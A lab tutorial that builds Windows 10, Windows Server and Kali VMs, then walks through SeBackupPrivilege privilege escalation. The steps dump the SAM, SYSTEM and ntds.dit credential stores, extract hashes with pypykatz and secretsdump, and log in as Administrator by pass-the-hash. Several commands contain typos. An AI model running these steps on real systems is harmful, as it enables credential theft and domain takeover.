## Exploit
[Windows PrivEsc - SeBackupPrivilege](https://www.youtube.com/watch?v=pWkWIa2dfHY&t=422s)

## Setup
### Windows 10 Setup
* Obtain a Windows 10 ISO and create the target VM for this exploit.
* Open Powershell as administrator and create a new user that will be used for the exploit.
> `net user arwen_svc Vilya123 /add`
* Check to see that the user was created successfully.
> `net user`
* Add the new user to the Remote Management Group.
> `net localgroup "Remote Management Users" arwen_svc /add
* Enable PSRemoting.
> `Enable-PSRemoting -Force`
* Install the module Carbon.
> `Install-Module -Name Carbon`
* Enable script running on the system.
> `Set-ExecutionPolicy RemoteSigned`
* Import the Carbon Module.
> `Import-Module Carbon`
* Grant SeBackupPrivilege to the created user.
> 'Grant-Privilege' -Identity arwen_svc -Privilege SeBackupPrivilege`
* Ensure the created user has SeBackupPrivilege.
> `Test-Privilege' -Identity arwen_svc -Privilege SeBackupPrivilege`
### Windows Server Setup
* Obtain a Windows Server 2019 iso and create a VM for this exploit.
* Go to Manage -> Add Roles and Features and add ADDS to the Server.
* Promote the Server to a Domain Controller to complete ADDS Setup.
* Go to Tools -> Active Directory Users and Computers and create a new user.
* Right click your new user and select Add to a group... Add the user to the "Backup Operators" and "Remote Management Users" groups.
### Kali Setup
* Obtain a Kali ISO and create the attacker VM for this exploit.
* Install evil-winrm with gem
> `sudo gem install evil-winrm`
* Install pypykatz with pip.
> `pip3 install pypykatz`
* Clone the github repository giuliano108/SeBackupPrivilege.
> `sudo git clone http://github.com/giuliano108/SeBackupPrivilege`
* Create a file called copy.txt with this contents:
> ```
> set context persistent nowriters
> set context metadata c:\temp\metadata.cab
> set verbose on
> add volume c: alias privesccopy
> create
> expose %privesccopy% x:
> ```
* use unix2dos to make the spacing in copy.txt proper for windows.
> `sudo unix2dos copy.txt`
* Install impacket.
> `sudo apt install python3-impacket.`
## Execution
### Windows 10 Exploit
* On the Kali box, use evil-winrm to get into the Windows 10 box.
> `evil-winrm -i _Windows 10 IP Address_ -u arwen_svc -p "Vilya123"`
* In evil-winrm check that you have SeBackupPrivilege.
> `whoami /priv`
* With this privilege we can read and access any file on the entire Windows 10 system. cd into C:\temp or create it if it doesn't exist yet.
> `mkdir C:\temp`

> `cd C:\temp`
* Create a copy of the system and sam registry hive in this folder.
> `reg save hklm\sam C:\sam.hive`

> `reg save hklm\system C:\temp\system.hive`
* download sam.hive and system.hive to the kali box and exit evil-winrm once the downloads have finished.
> `download sam.hive`

> `download system.hive`

> `exit`
 * Use pypykatz to extract the hashes from these .hive files.
> `pypykatz registry --sam sam.hive system.hive`
* copy the Administrator hash and use it to get into the Windows 10 box as Administrator with evil-winrm.
> `evil-windrm -i _Windows 10 IP Address_ -u Administrator -H "_paste Administrator hash here_"`
* If everything worked correctly you should now be in an escalated evil-winrm session on the Windows 10 box without even knowing what the Administrator password actually is.

### Windows Server Exploit
* On the Kali box, use evil-winrm to get into the Windows Server box.
> `evil-winrm -i _Windows Server IP Address_ -u arwen_svc -p "Vilya123"`
* In evil-winrm check that you have SeBackupPrivilege.
> `whoami /priv`
* With this privilege we can read and access any file on the entire Windows 10 system. cd into C:\temp or create it if it doesn't exist yet.
> `mkdir C:\temp`

> `cd C:\temp`
* Use evil-winrm's upload feature to move `copy.txt`, `SeBackupPrivilege/SeBackupPrivilegeCmdLets/bin/Debug/SeBackupPrivilegesCmdLets.dll` and `SeBackupPrivilege/SeBackupPrivilegeCmdLets/bin/Debug/SeBackupPrivilegesUtils.dll` into C:\temp onto the Windows Server.
> `upload copy.txt`

> `upload SeBackupPrivilege/SeBackupPrivilegeCmdLets/bin/Debug/SeBackupPrivilegesCmdLets.dll`

> `upload SeBackupPrivilege/SeBackupPrivilegeCmdLets/bin/Debug/SeBackupPrivilegesUtils.dll`
* Import the two .dll files.
> `Import-Module .\SeBackupPrivilegesCmdLets.dll`

> `Import-Module .\SeBackupPrivilegesUtils.dll`
* Use diskshadow to make a copy of the windows server c drive.
> `diskshadow /s copy.txt`
* Copy the new copy of `ntds.dit` that is not in use from the x: drive.
> `copy-FileSeBackupPrivilege X:\windows\ntds\ntds.dit C:\tempt\ntds.dit`
* Use reg to get a system.back file.
> `reg save hklm\system C:\temp\system.back`
* Use evil-winrm's download feature to move `ntds.dit` and `system.back` onto the kali box.
> `download ntds.dit`

> `download system.back`
* Use impacket secretsdump with `ntds.dit` and `system.back`.
> `impacket-secretsdump -ntds ntds.dit -system system.back local`
* This will display the hashes for every user on the entire domain. Copy the Administrator hash and use it to get into the Windows Server as Administrator with evil-winrm.
> `evil-windrm -i _Windows 10 IP Address_ -u Administrator -H "_paste Administrator hash here_"`
* If everything worked correctly you should now be in an escalated evil-winrm session on the Windows Server without even knowing what the Administrator password actually is.
